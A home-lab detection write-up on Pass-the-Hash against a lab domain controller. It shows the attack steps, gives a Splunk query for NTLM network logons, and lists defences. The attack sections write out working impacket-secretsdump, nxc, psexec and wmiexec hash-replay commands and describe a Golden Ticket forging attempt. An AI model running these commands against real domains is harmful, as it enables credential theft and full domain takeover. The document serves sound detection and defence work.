# Detection: Pass-the-Hash and taking over the Domain Controller

| | |
|---|---|
| **MITRE ATT&CK** | [T1550.002 — Use Alternate Authentication Material: Pass the Hash](https://attack.mitre.org/techniques/T1550/002/) |
| **Tactic** | Lateral Movement, Defense Evasion |
| **Data source** | Windows Security Event Log (`EventCode=4624`, `4776`) via Splunk Universal Forwarder |
| **Target** | DC01 (Domain Controller) |

## What the attack is

By Chapter 4 I had the administrator password hash out of the domain through DCSync. Pass-the-Hash is what you do with it. Windows NTLM authentication never checks the plaintext password; it proves you know the password by using its NT hash. So if you hold the hash, you can authenticate as that user without ever cracking it. You replay the hash and the domain treats you as the account.

That is the difference from Kerberoasting and AS-REP roasting. Those steal a hash you still have to crack offline. Pass-the-Hash skips cracking entirely: the hash itself is the credential.

What makes it matter:

- **No cracking, no password.** A 30-character random service account password is irrelevant if its hash leaks; the hash is as good as the password for NTLM.
- **It is how attackers move.** Dump a hash on one machine, replay it on the next, repeat until you reach a domain admin and then the DC.
- **It rides normal authentication.** The traffic is a valid NTLM logon, so it blends with anything else that still uses NTLM.

## Attacker's path

### 1. Get the hash

I already had the krbtgt hash from DCSync. For Pass-the-Hash I pulled the administrator account's NT hash the same way, through replication:

```bash
impacket-secretsdump lab.local/jsmith:'<password>'@192.168.x.x -just-dc-user administrator
```

The output line `Administrator:500:aad3b435...:<NThash>:::` holds the NT hash after the second colon. That hash is the credential for the next step.

### 2. Pass the hash

```bash
nxc smb 192.168.x.x -u administrator -H <NThash>
```

`-H` sends the hash in place of a password. The result:

```
SMB  192.168.x.x  445  DC01  [+] lab.local\administrator:<NThash> (Pwn3d!)
```

`(Pwn3d!)` means full admin access to the DC, authenticated with a hash I never cracked and a password I never knew.

### 3. From authenticated to in control

Authentication is not the same as control. To actually run commands on the DC, turn the hash into code execution. `psexec` does it over SMB:

```bash
impacket-psexec -hashes :<NThash> lab.local/administrator@192.168.x.x
```

It writes a service binary to the DC's `ADMIN$` share, registers a service, and runs it as `NT AUTHORITY\SYSTEM`.

![SYSTEM shell on the DC via Pass-the-Hash](../screenshots/18-psexec-system.png)

```
C:\Windows\system32> whoami
nt authority\system
C:\Windows\system32> hostname
DC01
```

SYSTEM on the domain controller is the top of the domain. From here I can read the whole directory, create accounts, or dump every secret. Chapter 7 is what I did next.

`psexec` is loud by design: it drops a binary and creates a service, which is exactly what the detection below keys on. The quieter alternative is `impacket-wmiexec -hashes :<NThash> lab.local/administrator@192.168.x.x`, which runs commands over WMI with no service and no dropped file. I kept to `psexec` here because I wanted the noisy, detectable version to catch.

## A detour: the Golden Ticket the DC refused

Before Pass-the-Hash I tried a Golden Ticket, since I already had the krbtgt hash. A Golden Ticket forges a Kerberos TGT signed with the krbtgt key, which in theory lets you mint a ticket for any user with any privileges. I forged one with `impacket-ticketer` and it was rejected: `KDC_ERR_TGT_REVOKED`.

![Golden Ticket rejected by the patched DC](../screenshots/20-golden-ticket-revoked.png)

I worked the standard fixes and it still failed:

- Forged for a **real** account (administrator) instead of a nonexistent one, to pass the CVE-2021-42287 existence check.
- Signed with the **AES256** krbtgt key instead of RC4.
- Added `-extra-pac` so the ticket carried the PAC_REQUESTOR structure the hardened KDC validates.
- Confirmed the krbtgt key was current and the Kali and DC clocks were within a minute.

It was still refused. That is the point worth recording: this DC runs Windows Server 2022 with the 2021/2022 Kerberos hardening (CVE-2021-42287, KB5020805) in full enforcement, and a standard impacket Golden Ticket does not get past it. Getting a forged ticket accepted on an enforced DC needs a Diamond Ticket (modifying a real TGT) rather than forging one from scratch.

I did not need it anyway. I already owned the domain through DCSync and Pass-the-Hash. The lesson is the useful part: knowing why an attack fails against a patched target is as much the job as knowing how it works, and "the hardening held" is a finding, not a dead end.

## What the DC logs

Pass-the-Hash authenticates over NTLM. In an Active Directory domain, interactive and service logons normally use Kerberos, so NTLM to the DC stands out.

| Field | Normal domain logon | Pass-the-Hash |
|---|---|---|
| `Authentication_Package` | `Kerberos` | `NTLM` |
| `Logon_Process` | `Kerberos` | `NtLmSsp` |
| `Logon_Type` | varies | `3` (network) |

![NTLM network logons from the attacker in Splunk](../screenshots/19-pth-detection.png)

There is also **Event 4776** (the DC validated NTLM credentials) for the account, which on a domain controller is another sign of NTLM where Kerberos is expected. `psexec` additionally leaves a service-install trail (Event 7045) and `ADMIN$` share access (5145), which is how you separate a Pass-the-Hash that just authenticated from one that ran code.

## The detection

```spl
index=windows host=DC01 EventCode=4624 Logon_Type=3 Authentication_Package=NTLM NOT Account_Name="*$"
| stats count values(Account_Name) as targets min(_time) as first_seen max(_time) as last_seen by Source_Network_Address
```

| Clause | Why |
|---|---|
| `EventCode=4624 Logon_Type=3` | A network logon. |
| `Authentication_Package=NTLM` | The anomaly: NTLM in a Kerberos-first domain. |
| `NOT Account_Name="*$"` | Drop machine-account noise. |
| `by Source_Network_Address` | Group by source, which is the attacker; the account is who they impersonated. |

I confirmed the field names and values in Splunk before writing this, the same way I did after the DCSync field-extraction miss. The real logons showed `Authentication_Package=NTLM`, `Logon_Process=NtLmSsp`, and the Kali address in `Source_Network_Address`, so the query matched on the first run.

A note on tuning: this fires on any NTLM network logon, and some environments still have legitimate NTLM. The strongest version pairs it with a privileged account (a Domain Admin over NTLM is almost never normal) and with the source being a workstation rather than a server.

## In the AI-triage pipeline

I added this to the triage agent as `pass_the_hash`. The actor is the source IP, not the account, because Pass-the-Hash has no authenticated attacker to name, only the address replaying the hash. Because the source was the same Kali host as the earlier attacks, the agent correlated it into the same case, and the live run came back with the chain `T1110.003 → T1558.003 → T1558.004 → T1550.002 → T1003.006`. The run is in [ai-triage/live-validation.md](../ai-triage/live-validation.md).

## Approaches I rejected

**Alerting on all NTLM everywhere:** too noisy in a mixed environment. Scoping to the DC and to privileged accounts, in a domain that otherwise runs on Kerberos, keeps the signal high.

**Relying on `Key Length = 0` as the Pass-the-Hash tell:** that was a reliable marker on older tooling, but modern tools negotiate a session key, so it is not dependable. The `Authentication_Package=NTLM` plus the source and account context is the sturdier signal.

## Defending against Pass-the-Hash in production

| Defense | What it does | Effort |
|---|---|---|
| **Restrict NTLM** | Group Policy "Network security: Restrict NTLM" cuts off the authentication the attack rides. | Medium |
| **Protected Users group + tiered admin** | Keeps privileged hashes off workstations, so there is nothing to dump and replay. | Medium |
| **Unique local admin passwords (LAPS)** | Stops one dumped local hash from unlocking every machine. | Low |
| **SMB signing** | Blocks the relay variants of credential reuse. | Low |
| **Monitor NTLM to the DC** | The detection in this chapter, plus 4776 and the psexec service-install trail (7045). | Low |
